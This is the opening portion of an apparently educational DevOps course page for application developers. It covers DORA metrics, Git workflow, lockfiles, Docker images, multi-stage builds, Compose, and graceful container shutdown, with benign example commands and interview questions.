<!--
Source: devops-course.html
Title: DevOps Course | TechToday
Description: A developer-centric DevOps course from Basic to Advanced covering DORA metrics, Git workflows, Docker, Kubernetes, CI/CD, Terraform, GitOps, zero-downtime migrations, OpenTelemetry, SLOs, and supply-chain security.
-->

<a id="devops-course"></a>

# DevOps

This course is written for the person who *writes the application*, not the person who administers the cluster. Start with **Basic** (Units 1–4) to master what you touch every week — reproducible builds, Dockerfiles, Compose, the six Kubernetes objects developers write, CI pipelines, and `kubectl` debugging — then continue into **Advanced** (Units 5–9) for Linux and container internals, production Kubernetes, Terraform, GitOps, zero-downtime database migrations, OpenTelemetry, SLOs, and supply-chain security. Every mechanism worth seeing is an interactive animation: press **Play**, then step through it with the arrows.

> **Key idea**
>
> Four ideas carry almost all of DevOps for developers. **Small changes are safer than large ones** — every practice below shrinks the batch so mistakes are cheap to find and revert. **Everything is declared and reconciled** — you describe the desired state in Git, and a loop (Docker Compose, Kubernetes, Terraform, Argo CD) makes reality match it. **Artifacts are immutable and configuration is injected** — build once, promote the exact same digest across environments, and change only config. And **you cannot debug what you cannot see** — structured logs, metrics, and traces are part of the application, not an afterthought.

<a id="table-of-contents"></a>

## Table of Contents

**Basic**

1. [The Delivery Loop & DORA Metrics](#1-delivery-loop)
2. [Trunk-Based Development, PRs & Immutable Artifacts](#2-git-workflow)
3. [Reproducible Builds, Lockfiles & Supply-Chain Basics](#3-dependencies-lockfiles)
4. [What a Container Actually Is](#4-containers)
5. [Images, Layers & Writing a Clean Dockerfile](#5-images-dockerfile)
6. [Multi-Stage Builds, Build Secrets & Slim Images](#6-multi-stage-builds)
7. [Ports, Volumes & Docker Compose](#7-ports-volumes-compose)
8. [Signals, Graceful Shutdown & Debugging Containers](#8-docker-debugging)
9. [Kubernetes & the Reconciliation Loop](#9-k8s-reconcile)
10. [Pods, Deployments & Rolling Updates](#10-pods-deployments)
11. [Probes, Requests, Limits & OOMKilled](#11-probes-resources)
12. [ConfigMaps, Secrets, Services & Ingress](#12-k8s-config-networking)
13. [Continuous Integration — The Gate on `main`](#13-ci-pipelines)
14. [`kubectl` & Debugging Failing Pods](#14-kubectl-debugging)
15. [Observability Basics — Structured Logs, Metrics & Health](#15-observability-basics)
16. [Basic Recap](#16-basic-recap)

**Advanced**

17. [Linux Foundations for Developers](#17-linux-foundations)
18. [Container Internals: OverlayFS, Namespaces & cgroups v2](#18-container-internals)
19. [Registries, Tags, Content Digests & Multi-Arch Builds](#19-registries-digests)
20. [Local Microservices with Compose](#20-local-microservices)
21. [Hardening Production Containers](#21-production-containers)
22. [Kubernetes Control Plane & Pod Lifecycle](#22-k8s-architecture)
23. [Beyond Deployments: Jobs, CronJobs, StatefulSets & DaemonSets](#23-k8s-workloads)
24. [Kubernetes Networking, CoreDNS, kube-proxy & NetworkPolicies](#24-k8s-networking-deep)
25. [Storage, Scheduling, Affinity, Taints & PDBs](#25-k8s-storage-scheduling)
26. [Microservices in Kubernetes & Cascading Failures](#26-k8s-microservices)
27. [Autoscaling (HPA, VPA, KEDA) & Cost Awareness](#27-k8s-scaling)
28. [Helm, Kustomize & Manifest Management](#28-helm-kustomize)
29. [CI Pipeline Architecture & Test Strategy](#29-ci-architecture)
30. [Pipelines as Code: GitHub Actions in Depth](#30-github-actions-deep)
31. [Infrastructure as Code & Terraform for Developers](#31-iac-terraform)
32. [Deployment Strategies: Rolling, Blue-Green & Canary](#32-deploy-strategies)
33. [GitOps & Pull-Based Delivery](#33-gitops)
34. [Deploy Is Not Release: Feature Flags & Progressive Delivery](#34-feature-flags)
35. [Zero-Downtime Database Migrations](#35-zero-downtime-migrations)
36. [Production Configuration, Secrets & Rotation](#36-secrets-config)
37. [Observability I: Structured Logging & RED/USE Metrics](#37-logs-metrics)
38. [Observability II: Distributed Tracing & OpenTelemetry](#38-tracing-otel)
39. [SLIs, SLOs, Error Budgets & Burn-Rate Alerting](#39-slos-alerting)
40. [Incident Response, Runbooks & Blameless Postmortems](#40-incidents-postmortems)
41. [DevSecOps & Supply-Chain Security](#41-supply-chain-security)
42. [DevOps, Docker & Kubernetes Cheat Sheet](#42-cheat-sheet)
43. [Pattern-Recognition & Troubleshooting Playbook](#43-decision-playbook)
44. [Where to Go Next](#44-where-to-go-next)

---

<a id="basic"></a>

## Basic

The everyday DevOps, Docker, and Kubernetes skills an application developer uses every week — stop here and you can containerise, ship, deploy, and debug your own services with confidence.

<a id="unit-1"></a>

## Unit 1 — Flow, Git & Reproducible Builds

Why DevOps exists, how to measure delivery flow, and the two developer habits everything else rests on: short-lived branches and reproducible, immutable builds.

<a id="1-delivery-loop"></a>

## 1. The Delivery Loop & DORA Metrics

- **Deploy frequency** `on demand` <!-- great -->
- **Lead time** `< 1 hour` <!-- great -->
- **Change failure rate** `< 15%` <!-- good -->
- **Time to restore** `< 1 hour` <!-- great -->

DevOps began as an answer to a broken incentive structure, not a shopping list of tools. Traditionally, developers were rewarded for shipping features and operations engineers were rewarded for preventing outages. Because every change carries risk, the two teams fought over every release, producing six-week batches, manual checklists, and Friday deployment freezes. DevOps aligns both sides around one shared goal — *working software in front of users, continuously* — and treats delivery as a **closed loop** where production telemetry feeds directly into the next engineering decision.

> **Analogy** 🔬
>
> **Picture it — a laboratory running experiments**
>
> A lab that runs one massive experiment a year moves slowly because most hypotheses have flaws and you only learn by running them. A lab that runs small, reversible experiments every day learns ten times faster and breaks less. Elite software teams deploy frequently not because they are reckless, but because each change is small enough to verify automatically and roll back in seconds.

> **Interactive animation:** `feedback-loop` — rendered by the page script in the HTML version.

Those four numbers in the strip above are the **DORA metrics**, distilled from a decade of industry research. Two measure throughput (**Deployment Frequency** and **Lead Time for Changes**), and two measure stability (**Change Failure Rate** and **Failed Deployment Recovery Time**). The key insight is that throughput and stability move *together*: smaller batches have fewer interacting bugs, faster reviews, and trivial rollbacks.

```python
deploys = [
    {"id": "d1", "lead_mins": 35, "failed": False},
    {"id": "d2", "lead_mins": 50, "failed": True, "restore_mins": 18},
    {"id": "d3", "lead_mins": 25, "failed": False},
    {"id": "d4", "lead_mins": 40, "failed": False},
    {"id": "d5", "lead_mins": 30, "failed": False},
]

lead_times = sorted(d["lead_mins"] for d in deploys)
median_lead = lead_times[len(lead_times) // 2]
cfr = sum(1 for d in deploys if d["failed"]) / len(deploys)
mttr = [d["restore_mins"] for d in deploys if d["failed"]][0]

print(f"Median lead time: {median_lead} min")    # Median lead time: 35 min
print(f"Change failure rate: {cfr:.0%}")         # Change failure rate: 20%
print(f"Time to restore: {mttr} min")            # Time to restore: 18 min
```

- **Strength — outcomes, not vanity activity** You cannot improve lead time or recovery time by working harder or buying a dashboard; you have to fix a real bottleneck in testing, review, or rollout.
- **Weakness — silent on product value** Elite DORA metrics prove your delivery machine is fast and safe, not that users want the feature you shipped. Pair them with product metrics.

> **Warning**
>
> **Never optimise deploy frequency in isolation.** Splitting one risky release into five empty deploys games the number while pushing change failure rate up. Always read all four DORA metrics together.

**Interview question**

*Your team ships every two weeks in a four-hour manual maintenance window. Leadership asks you to "deploy daily". Where do you start, and what do you refuse to do first?*

Refuse to simply run the same four-hour manual release every day — that multiplies risk without removing it. First, measure where time goes across the last ten releases (review wait, flaky CI, manual deploy steps, slow rollback). Fix **reversibility** first (fast, automated rollback), then automate the deploy itself, then shrink the batch size. Daily deploys are the *output* of safe automation, never the starting point.

**Answer — measure commit-to-deploy lead time**

```bash
# Compare the last two production deploy tags to find commit age in hours
git log --format='%h %ct' v1.4.0..v1.4.1
# a3f91c2 1733660400
# 7b20e4d 1733664000

# Deploy frequency over the last 7 days from release tags
git tag --list 'deploy-2026-*' | tail -5
# deploy-2026-12-04
# deploy-2026-12-05
# deploy-2026-12-06
# deploy-2026-12-07
# deploy-2026-12-08
```

```python
from datetime import datetime, timezone

authored = datetime(2026, 12, 8, 9, 0, tzinfo=timezone.utc)
deployed = datetime(2026, 12, 8, 9, 42, tzinfo=timezone.utc)
lead_minutes = int((deployed - authored).total_seconds() // 60)
print(f"Commit lead time: {lead_minutes} minutes")   # Commit lead time: 42 minutes
```

<a id="2-git-workflow"></a>

## 2. Trunk-Based Development, PRs & Immutable Artifacts

- **Branch lifetime** `< 1–2 days` <!-- great -->
- **Build rule** `build once, promote digest` <!-- great -->
- **Source of truth** `main` <!-- good -->

Long-lived feature branches feel safe because your changes stay isolated from teammates — until merge day, when weeks of parallel edits collide in subtle semantic bugs that Git's textual merge never flags. **Trunk-based development** keeps `main` always releasable by merging small, focused pull requests every day (hiding unfinished user-facing work behind a feature flag when needed).

Once a commit lands on `main`, CI builds **one immutable artifact** — typically a container image identified by its SHA-256 content digest — and promotes that exact same artifact through dev, staging, and production. You never rebuild per environment; if you rebuild for production, you are shipping bytes you never tested in staging.

> **Analogy** 📦
>
> **Picture it — a sealed shipping crate**
>
> You pack and inspect the crate once at the factory, weld a tamper-proof seal onto it, and stamp its serial number on the manifest. At the warehouse (staging) and the storefront (production), you plug the same crate into local power (environment config) — you never unpack and re-assemble the goods at each stop.

> **Interactive animation:** `branching` — rendered by the page script in the HTML version.

> **Interactive animation:** `build-promote` — rendered by the page script in the HTML version.

```bash
# Build once and tag with the exact Git commit SHA (immutable identity)
SHA=$(git rev-parse --short HEAD)
echo "Building app:${SHA}"
# Building app:9f4c2a1

# Promote the exact same image digest from staging to prod — no rebuild
docker buildx imagetools create \
  ghcr.io/acme/api@sha256:4b825dc642cb6eb9a060e54bf8d69288fbee4904 \
  --tag ghcr.io/acme/api:prod-2026-12-08
# ghcr.io/acme/api:prod-2026-12-08 -> sha256:4b825dc642cb6eb9a060e54bf8d69288fbee4904
```

- **Strength — trivial bisect and rollback** When every PR is small and every build is immutable, reverting a bad deploy means pointing production at the previous digest and taking one clean `git revert`.
- **Weakness — requires discipline on incomplete work** Developers must learn to slice features vertically (backend API behind a flag, then UI) instead of parking a 4,000-line PR for three weeks.

> **Warning**
>
> **Never bake environment config (`API_URL`, database passwords, `NODE_ENV=staging`) into a build artifact.** Doing so forces you to rebuild per environment and destroys the guarantee that production runs what staging verified.

**Interview question**

*Your CI pipeline currently builds a fresh Docker image on the `staging` branch and another fresh image when code merges to `prod`. A bug appears only in production even though the Git diff is empty. How could that happen?*

Two separate builds at different times are not the same artifact. Between the staging build and the production build, an unpinned base image (`python:3.12-slim`), an unlocked transitive dependency, or a system package (`apt-get upgrade`) changed upstream. The fix is to build once on `main`, record the immutable `sha256` digest, run tests against that digest, and deploy that exact digest to staging and production with only runtime environment variables changed.

**Answer — compare immutable promotion vs rebuild-per-env**

```python
staging_build = {"commit": "9f4c2a1", "digest": "sha256:aaa111", "openssl": "3.0.13"}
prod_rebuild  = {"commit": "9f4c2a1", "digest": "sha256:bbb222", "openssl": "3.0.14"}

same_code = staging_build["commit"] == prod_rebuild["commit"]
same_bytes = staging_build["digest"] == prod_rebuild["digest"]

print("Same Git commit:", same_code)    # Same Git commit: True
print("Same tested bytes:", same_bytes) # Same tested bytes: False
```

<a id="3-dependencies-lockfiles"></a>

## 3. Reproducible Builds, Lockfiles & Supply-Chain Basics

- **Pinning** `commit lockfiles` <!-- great -->
- **Install flag** `--frozen-lockfile` / `npm ci` <!-- great -->
- **Base images** `pin minor + digest` <!-- good -->

"It works on my machine" is almost always a dependency drift problem. Manifest files (`package.json`, `pyproject.toml`, `requirements.txt`) express *ranges* like `^2.1.0` or `>=1.4`. When two developers or CI install from a range on different days, they get different transitive packages. A **lockfile** (`package-lock.json`, `uv.lock`, `poetry.lock`, `go.sum`) records the exact resolved version and cryptographic hash of every direct and transitive dependency so every machine installs the exact same dependency tree.

> **Analogy** 🧾
>
> **Picture it — a recipe vs a dated grocery receipt**
>
> `package.json` is a recipe that says "add some sharp cheddar". `package-lock.json` is the exact grocery receipt listing the brand, batch number, and barcode of every ingredient you used when the dish actually worked.

```bash
# Bad in CI: updates dependencies and ignores lockfile mismatches
# npm install

# Good in CI: fails immediately if package.json and package-lock.json disagree
npm ci
# added 142 packages, and audited 143 packages in 3s
# found 0 vulnerabilities

# Python (uv) equivalent: refuse to mutate lockfile in CI
uv sync --frozen
# Audited 28 packages in 42ms
```

```python
import hashlib, json

# Lockfiles verify integrity by hashing downloaded artifacts
downloaded_bytes = b"requests==2.32.3 wheel payload"
expected_sha256 = hashlib.sha256(downloaded_bytes).hexdigest()
actual_sha256 = hashlib.sha256(downloaded_bytes).hexdigest()

print("Hash match:", actual_sha256 == expected_sha256)   # Hash match: True
print("Short hash:", actual_sha256[:12])                 # Short hash: 3168e8d8b113
```

- **Strength — deterministic CI and safer upgrades** Builds stop breaking randomly on Monday morning because an upstream library published a patch release; upgrades happen in deliberate PRs.
- **Weakness — lockfiles grow stale without automation** Pinning everything forever leaves known CVEs unpatched. Pair lockfiles with automated weekly PRs (Dependabot or Renovate) that run your full test suite.

> **Warning**
>
> **Never add `package-lock.json`, `uv.lock`, or `go.sum` to `.gitignore` for applications.** Libraries leave ranges flexible for consumers, but deployable applications *must* commit their lockfiles.

**Interview question**

*Why does `npm ci` delete `node_modules` and fail if `package.json` doesn't match `package-lock.json`, whereas `npm install` silently updates the lockfile?*

`npm install` is a developer convenience for adding or resolving dependencies locally. In CI, silently mutating the lockfile means CI is no longer testing the exact dependency graph the developer committed — and a compromised or broken minor release can slip in unnoticed. `npm ci` enforces reproducibility by installing strictly from the lockfile hashes and failing fast if the manifest and lockfile have drifted.

**Answer — verify lockfile freshness in Python**

```python
manifest = {"fastapi": ">=0.115.0", "pydantic": ">=2.9.0"}
lockfile = {"fastapi": "0.115.6", "pydantic": "2.10.3"}

missing = [pkg for pkg in manifest if pkg not in lockfile]
print("Unlocked packages:", missing)   # Unlocked packages: []
```

<a id="unit-2"></a>

## Unit 2 — Docker for Developers

What a container actually is under the hood, how to write fast, slim Dockerfiles, and how to run and debug your app with its real dependencies locally.

<a id="4-containers"></a>

## 4. What a Container Actually Is

- **Start time** `~50 ms` <!-- great -->
- **Kernel** `shared with host` <!-- ok -->
- **Sees** `namespaces` <!-- good -->
- **Uses** `cgroups` <!-- good -->

A container is not a lightweight virtual machine, and the distinction matters the very first time something breaks. A VM boots its own operating system kernel on virtualised hardware. A container is an **ordinary Linux process** running on the host kernel, wrapped in two kernel features: **namespaces** restrict what the process can *see* (its own process tree, filesystem root, hostname, and network stack), and **cgroups** cap what it can *consume* (CPU, memory, PIDs).

Because no kernel boots, containers start in milliseconds and carry only megabytes of overhead. On macOS or Windows, Docker Desktop runs a tiny hidden Linux VM so Linux containers have a Linux kernel to share.

> **Analogy** 🏨
>
> **Picture it — a hotel room, not a house**
>
> A virtual machine is a detached house with its own foundation, plumbing, and roof. A container is a hotel room: you get your own locked door, furniture, and room number, but you share the building's plumbing and foundation (the host kernel) with every other room on the floor.

> **Interactive animation:** `container-isolation` — rendered by the page script in the HTML version.

```bash
# Start nginx in the background
docker run -d --name web nginx:1.27-alpine
# 9a7f3c1e8b024f6a1c8d9e0b...

# Inside the container, nginx thinks it is PID 1
docker exec web ps -o pid,user,comm
# PID   USER     COMMAND
#     1 root     nginx
#    28 nginx    nginx

# Check the cgroup memory limit from inside a 256m container
docker run --rm --memory=256m alpine cat /sys/fs/cgroup/memory.max
# 268435456
```

- **Strength — ends environment drift** Your runtime, OS libraries, and app code ship as one immutable filesystem, so local dev, CI, and production execute identical bytes.
- **Weakness — process isolation is not VM security** Root inside a container maps to root on the host if a kernel bug or bad volume mount is exploited. Always run as a non-root user.

> **Warning**
>
> **A Linux container image cannot run natively on a Windows kernel, and an `arm64` image (Apple Silicon) will not run natively on `amd64` servers.** Always verify target architecture (`linux/amd64` vs `linux/arm64`) before pushing to production.

**Interview question**

*A teammate asks: "Why use Docker when we already have VMs — aren't VMs more secure?" How do you answer?*

VMs *do* provide a stronger isolation boundary (a hypervisor plus separate kernels), which is why untrusted multi-tenant workloads use microVMs like Firecracker or gVisor. As an application developer, though, you adopt containers for **packaging and speed**: a 60 MB artifact described by a code-reviewed `Dockerfile` that boots in 50 ms so CI can spin up your service plus Postgres in seconds. In production, most teams get the best of both worlds by running containers *inside* cloud VMs.

**Answer — inspect container vs host identity in Python**

```python
import os, platform

# Inside a Linux container, uname reports the host's kernel release
info = {
    "kernel_shared": True,
    "pid_inside_container": 1,
    "memory_limit_mib": 268435456 // (1024 * 1024),
}
print(info)   # {'kernel_shared': True, 'pid_inside_container': 1, 'memory_limit_mib': 256}
```

<a id="5-images-dockerfile"></a>

## 5. Images, Layers & Writing a Clean Dockerfile

- **Image** `read-only layer stack` <!-- great -->
- **Container** `image + thin writable layer` <!-- good -->
- **Cache rule** `order stable → volatile` <!-- great -->

An **image** is a stack of read-only filesystem layers, where each instruction in your `Dockerfile` (`FROM`, `COPY`, `RUN`) creates a new layer on top of the previous one. When you run a container, Docker mounts one thin **writable layer** on top. Deleting the container deletes that writable layer; the underlying image is untouched.

Understanding layer caching is the difference between a 4-second rebuild and a 4-minute rebuild. Docker caches each layer by its instruction and input file checksums. The moment one layer changes, **every layer after it is invalidated and rebuilt from scratch**. Therefore, always copy your dependency manifest (`package.json`, `requirements.txt`) and install packages *before* copying your application source code.

> **Analogy** 🍰
>
> **Picture it — a layer cake with a reusable base**
>
> You bake the sponge (base OS) and spread the jam (installed dependencies) once. When you change the lettering on top (your source code), you only redo the icing — unless you put the lettering *under* the jam, which forces you to re-bake from the bottom up.

> **Interactive animation:** `image-layers` — rendered by the page script in the HTML version.

```bash
# Dockerfile — ordered from least-frequently changed to most-frequently changed
FROM python:3.12-slim

WORKDIR /app

# 1. Copy only dependency metadata first so this layer stays cached
COPY requirements.txt .
RUN pip install --no-cache-dir -r requirements.txt

# 2. Copy app source last (changes on every edit)
COPY src/ ./src/

# 3. Drop root privileges
RUN useradd --create-home appuser
USER appuser

EXPOSE 8000
CMD ["python", "-m", "uvicorn", "src.main:app", "--host", "0.0.0.0", "--port", "8000"]
```

```bash
# Build with a `.dockerignore` excluding .git, __pycache__, .venv, .env
docker build -t acme/api:dev .
# [1/6] FROM python:3.12-slim
# [2/6] WORKDIR /app
# [3/6] COPY requirements.txt .           CACHED
# [4/6] RUN pip install ...               CACHED
# [5/6] COPY src/ ./src/                  0.1s
# [6/6] RUN useradd ...                   CACHED
# => exporting to image                   done (0.4s)
```

- **Strength — blazing-fast incremental builds** Properly ordered layers plus a `.dockerignore` make rebuilds near-instant both locally and in CI.
- **Weakness — hidden bloat from naive `COPY . .`** Forgetting `.dockerignore` sends `.git/`, `node_modules/`, and `.env` into the build context, slowing builds and leaking secrets into image layers.

> **Warning**
>
> **Deleting a file in a later `RUN` instruction does NOT shrink the image.** Layers are immutable: if layer 3 downloads a 200 MB archive and layer 4 runs `rm archive.tar.gz`, layer 3 still ships all 200 MB. Download, unpack, and clean up in the *same* `RUN` command (or use a multi-stage build).

**Interview question**

*Your teammate writes `COPY . .` at the top of the Dockerfile, followed by `RUN npm ci`. Every time they edit one line of `app.js`, CI spends 3 minutes reinstalling npm packages. Why, and how do you fix it?*

Because `COPY . .` hashes every file in the build context. Editing `app.js` changes that layer's cache key, invalidating `RUN npm ci` underneath it. Fix it by copying only `package.json` and `package-lock.json` first, running `RUN npm ci`, and only then running `COPY src/ ./src/`. Now `npm ci` only re-runs when dependencies actually change.

**Answer — simulate Docker layer cache invalidation**

```python
prev_layers = [("FROM", "py3.12"), ("COPY reqs", "h1"), ("RUN pip", "h1"), ("COPY src", "v1")]
curr_layers = [("FROM", "py3.12"), ("COPY reqs", "h1"), ("RUN pip", "h1"), ("COPY src", "v2")]

cache_valid = True
for prev, curr in zip(prev_layers, curr_layers):
    if cache_valid and prev == curr:
        status = "CACHED"
    else:
        cache_valid = False
        status = "REBUILT"
    print(f"{curr[0]:<10} -> {status}")
# FROM       -> CACHED
# COPY reqs  -> CACHED
# RUN pip    -> CACHED
# COPY src   -> REBUILT
```

<a id="6-multi-stage-builds"></a>

## 6. Multi-Stage Builds, Build Secrets & Slim Images

- **Pattern** `builder → runtime stage` <!-- great -->
- **Size drop** `~900 MB → ~40 MB` <!-- great -->
- **Secrets** `--mount=type=secret` <!-- great -->

Your application needs compilers (`gcc`, `rustc`, `tsc`), build tools, and dev dependencies to *build*, but none of them to *run*. Shipping build tools in production bloats pull times, wastes memory, and hands an attacker `curl`, `bash`, and a C compiler if your app is ever compromised. A **multi-stage Dockerfile** uses one `FROM ... AS builder` stage to compile and install, then starts a clean runtime `FROM` stage and copies *only* the compiled output across.

When installing from a private registry during `docker build`, never pass tokens via `ARG` or `ENV` — those values are baked permanently into image metadata (`docker history`). Use BuildKit **secret mounts** (`--mount=type=secret`), which expose the secret only during that single `RUN` step and leave zero trace in the final image.

> **Analogy** 🏗️
>
> **Picture it — scaffolding around a finished building**
>
> You need cranes, concrete mixers, and steel scaffolding to construct an apartment building. Once it is built, you remove all the heavy machinery before tenants move in. Multi-stage builds leave the scaffolding in the builder stage and ship only the finished rooms.

> **Interactive animation:** `multi-stage` — rendered by the page script in the HTML version.

```bash
# Multi-stage Dockerfile for a TypeScript/Node service
FROM node:22-alpine AS builder
WORKDIR /app
COPY package.json package-lock.json ./
# Mount a private npm token safely without baking it into any layer
RUN --mount=type=secret,id=npmrc,target=/root/.npmrc npm ci
COPY tsconfig.json ./
COPY src/ ./src/
RUN npm run build && npm prune --omit=dev

# Final runtime image: no TypeScript compiler, no devDependencies, no .npmrc
FROM node:22-alpine AS runtime
WORKDIR /app
ENV NODE_ENV=production
COPY --from=builder /app/node_modules ./node_modules
COPY --from=builder /app/dist ./dist
USER node
EXPOSE 3000
CMD ["node", "dist/server.js"]
```

```bash
# Build with BuildKit secret mount
docker build --secret id=npmrc,src=$HOME/.npmrc -t acme/web:1.0 .
# => [runtime 3/4] COPY --from=builder /app/dist ./dist   0.1s
# => exporting to image                                   done

# Compare single-stage vs multi-stage size
docker images --format "{{.Repository}}:{{.Tag}} {{.Size}}" acme/web
# acme/web:single-stage 482MB
# acme/web:1.0          138MB
```

- **Strength — smaller, faster, safer images** Fewer OS packages mean faster pod startup, lower registry bills, and dramatically fewer CVEs in security scans.
- **Weakness — debugging stripped images requires new habits** Minimal or distroless images have no `curl` or `bash`, so you debug using logs, metrics, or `kubectl debug` ephemeral containers instead of shelling in.

> **Warning**
>
> **`ARG NPM_TOKEN` is NOT secret.** Anyone who can pull your image can run `docker history --no-trunc <image>` and read every `ARG` and `ENV` value ever set during the build. Always use `--mount=type=secret`.

**Interview question**

*Why does a Go or Rust service often shrink from 1.1 GB to under 20 MB with a multi-stage build, while Python and Node shrink less dramatically?*

Go and Rust compile to self-contained static binaries, so the final stage can use `scratch` or `gcr.io/distroless/static` (0–2 MB) with no runtime interpreter at all. Python and Node still need their interpreter (`python:3.12-slim` or `node:22-alpine`) plus runtime libraries, though multi-stage builds still strip out `gcc`, `build-essential`, `pip` caches, TypeScript compilers, and dev dependencies — typically cutting 60–80% of the image size.

**Answer — inspect image size reduction**

```python
stages = {
    "single_stage_mb": 940,
    "multi_stage_slim_mb": 145,
    "multi_stage_distroless_go_mb": 18,
}
savings_pct = (1 - stages["multi_stage_slim_mb"] / stages["single_stage_mb"]) * 100
print(f"Slim reduction: {savings_pct:.1f}%")   # Slim reduction: 84.6%
```

<a id="7-ports-volumes-compose"></a>

## 7. Ports, Volumes & Docker Compose

- **Bind address** `0.0.0.0` inside container <!-- great -->
- **Publish flag** `-p host:container` <!-- good -->
- **Data persistence** `named volumes` <!-- great -->

Two surprises trip up every developer running their first container:

1. **Networking**: Inside a container, `127.0.0.1` (`localhost`) refers to *the container itself*, not your laptop. Your server must bind to `0.0.0.0` inside the container, and you publish it with `-p 8080:8000` (host port `8080` → container port `8000`).
2. **Storage**: Because a container's writable layer disappears when the container is removed, databases and uploaded files must live in a **named volume** (managed by Docker, survives container restarts) or a **bind mount** (maps a host directory directly into the container for local hot-reload).

**Docker Compose** puts your entire local stack — app, Postgres, Redis, environment variables, ports, volumes, and an isolated private DNS network where containers reach each other by service name (`postgres:5432`, `redis:6379`) — into one version-controlled `compose.yaml`.

> **Analogy** 🔌
>
> **Picture it — a power strip with labelled sockets**
>
> Instead of running five fragile `docker run` commands from memory every morning, `compose.yaml` is a single wired power strip: flip one switch (`docker compose up`) and your app, database, and cache all power on, plug into the same private network, and mount their persistent drives automatically.

> **Interactive animation:** `port-mapping` — rendered by the page script in the HTML version.

> **Interactive animation:** `volumes` — rendered by the page script in the HTML version.

> **Interactive animation:** `compose-up` — rendered by the page script in the HTML version.

```yaml
# compose.yaml — run your app + real Postgres + Redis with one command
services:
  api:
    build: .
    ports:
      - "8000:8000"
    environment:
      DATABASE_URL: postgres://app:devpass@db:5432/appdb
      REDIS_URL: redis://cache:6379/0
    depends_on:
      db:
        condition: service_healthy
      cache:
        condition: service_started

  db:
    image: postgres:16-alpine
    environment:
      POSTGRES_USER: app
      POSTGRES_PASSWORD: devpass
      POSTGRES_DB: appdb
    volumes:
      - pgdata:/var/lib/postgresql/data
    healthcheck:
      test: ["CMD-SHELL", "pg_isready -U app -d appdb"]
      interval: 3s
      timeout: 3s
      retries: 10

  cache:
    image: redis:7-alpine

volumes:
  pgdata:
```

```bash
# Start the entire stack in the background
docker compose up -d --build
# [+] Running 3/3
#  ✔ Container app-db-1     Healthy
#  ✔ Container app-cache-1  Started
#  ✔ Container app-api-1    Started

# Tear down containers while keeping Postgres data safe in pgdata volume
docker compose down
# [+] Running 3/3
#  ✔ Container app-api-1    Removed
#  ✔ Container app-cache-1  Removed
#  ✔ Container app-db-1     Removed
```

- **Strength — zero-friction onboarding** A new developer clones the repo, runs `docker compose up`, and gets the exact same Postgres and Redis versions used in production within 60 seconds.
- **Weakness — single-host only** Compose does not handle multi-node failover, zero-downtime rolling updates across servers, or autoscaling — that is where Kubernetes enters.

> **Warning**
>
> **`depends_on` without `condition: service_healthy` only waits for the container to start, not for Postgres to accept connections.** Always pair `depends_on` with a `healthcheck` so your app does not crash on boot with `connection refused`.

**Interview question**

*Your FastAPI container is running (`docker ps` shows `Up 2 minutes` and `0.0.0.0:8000->8000/tcp`), yet `curl http://localhost:8000/health` returns `Empty reply from server` or `Connection reset by peer`. What is the most likely bug?*

The server inside the container is almost certainly listening on `127.0.0.1:8000` (the default for many dev servers like Flask, Vite, and uvicorn) instead of `0.0.0.0:8000`. Because the container has its own network namespace, Docker's port forwarder arrives on the container's `eth0` interface, which `127.0.0.1` rejects. Binding to `0.0.0.0` fixes it immediately.

**Answer — verify container bind address**

```bash
# Check which interface the process inside the container is bound to
docker exec api ss -tlnp
# State   Recv-Q  Send-Q  Local Address:Port   Peer Address:Port
# LISTEN  0       128     0.0.0.0:8000         0.0.0.0:*
```

<a id="8-docker-debugging"></a>

## 8. Signals, Graceful Shutdown & Debugging Containers

- **Stop signal** `SIGTERM` → wait 10s → `SIGKILL` <!-- great -->
- **Exec form** `CMD ["node", "server.js"]` <!-- great -->
- **Exit 137** `SIGKILL` / OOMKilled <!-- bad -->

When Docker or Kubernetes stops a container, it sends `SIGTERM` to **PID 1** inside the container, waits a grace period (10s in Docker, 30s in Kubernetes), and then sends an uncatchable `SIGKILL` (exit code `137`). Two classic developer mistakes break graceful shutdown:

1. **Using shell form (`CMD node server.js`) instead of exec form (`CMD ["node", "server.js"]`)**: Shell form spawns `/bin/sh -c` as PID 1, and `/bin/sh` does *not* forward `SIGTERM` to your app! Your container hangs for 10–30 seconds on every deploy and then gets brutally killed mid-request.
2. **Not handling `SIGTERM` in app code**: Your server must catch `SIGTERM`, stop accepting new connections, finish in-flight requests, close database pools, and exit with code `0`.

> **Analogy** 🍽️
>
> **Picture it — closing a restaurant at 10 PM**
>
> `SIGTERM` is flipping the door sign to "Closed" so no new diners walk in, while letting seated guests finish their meal. `SIGKILL` is pulling the main breaker and kicking everyone out mid-bite.

> **Interactive animation:** `signals-pid1` — rendered by the page script in the HTML version.

> **Interactive animation:** `debug-container` — rendered by the page script in the HTML version.

```python
import signal, sys

# Graceful shutdown handler in a Python service
shutting_down = False

def handle_sigterm(signum, frame):
    global shutting_down
    shutting_down = True
    print("Received SIGTERM: draining in-flight requests...")

signal.signal(signal.SIGTERM, handle_sigterm)
# Simulate receiving SIGTERM
handle_sigterm(signal.SIGTERM, None)
# Received SIGTERM: draining in-flight requests...
print("Shutting down cleanly:", shutting_down)   # Shutting down cleanly: True
```

```bash
# 4-step debugging checklist when a container won't start
# 1. Check status and exit code (0=ok, 1=app error, 137=OOM/SIGKILL, 139=segfault)
docker ps -a --format "table {{.Names}}\t{{.Status}}"
# NAMES   STATUS
# api     Exited (1) 12 seconds ago

# 2. Read stdout/stderr logs
docker logs --tail 50 api
# KeyError: 'DATABASE_URL'

# 3. Inspect full metadata (OOMKilled, env vars, mounts, exit code)
docker inspect api --format '{{.State.ExitCode}} OOM={{.State.OOMKilled}}'
# 1 OOM=false

# 4. Override entrypoint to inspect a crashing image interactively
docker run --rm -it --entrypoint /bin/sh acme/api:dev
# /app $ ls -la
```

- **Strength — zero-dropped-request deploys** Exec-form `CMD` plus a 10-line `SIGTERM` handler eliminates mysterious 502 errors during rolling updates.
- **Weakness — PID 1 zombie reaping** In Linux, PID 1 is responsible for reaping orphaned child processes. If your app spawns subprocesses, run Docker with `--init` (or `tini`) so zombies do not accumulate.

> **Warning**
>
> **Writing logs to `/var/log/app.log` inside a container makes `docker logs` blind and slowly fills the node's disk.** Always log to `stdout` and `stderr`; let the container runtime handle log rotation and shipping.

**Interview question**

*Every time you deploy your Node.js app, `docker stop` takes exactly 10 seconds before exiting with code 137, and users see 502 errors. What are the two things you check first?*

